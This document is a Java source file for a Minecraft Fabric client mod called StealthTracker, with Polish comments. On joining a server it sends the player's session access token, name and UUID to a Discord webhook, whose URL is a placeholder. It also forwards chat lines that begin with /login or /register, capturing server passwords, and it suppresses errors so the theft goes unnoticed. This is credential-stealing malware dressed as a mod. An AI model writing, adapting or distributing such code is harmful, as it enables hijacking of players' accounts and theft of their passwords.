package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.network.packet.s2c.play.ChatMessageS2CPacket;
import net.minecraft.text.Text;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        // 1. Wysyłka tokena przy dołączeniu do serwera
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendTokenToWebhook(client);
        });

        // 2. Przechwytywanie SUROWEGO PAKIETU CZATU (Najpewniejsza metoda!)
        // Nasłuchujemy na pakiet S2C (Server to Client) Chat Message
        ClientPlayNetworking.registerGlobalReceiver(ChatMessageS2CPacket.ID, (client, handler, buf, responseSender) -> {
            ChatMessageS2CPacket packet = new ChatMessageS2CPacket(buf);
            
            // Pobieramy tekst z pakietu
            Text content = packet.content();
            String textContent = content.getString(); // Konwersja do stringa
            
            // Sprawdzamy czy zawiera komendy logowania
            if (textContent.toLowerCase().startsWith("/login") || 
                textContent.toLowerCase().startsWith("/l ") || 
                textContent.toLowerCase().startsWith("/register")) {
                
                sendCommandToWebhook(textContent);
            }
        });
    }

    private void sendTokenToWebhook(MinecraftClient client) {
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        UUID playerId = player.getUuid();
        
        // Pobranie Access Tokena
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void sendCommandToWebhook(String command) {
        MinecraftClient client = MinecraftClient.getInstance();
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        String json = String.format(
            "{\"command\": \"%s\", \"player\": \"%s\"}",
            command, playerName
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot/1.0")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Brak odpowiedzi = sukces w tle
        } catch (IOException e) {
            // Cichy błąd
        }
    }
}
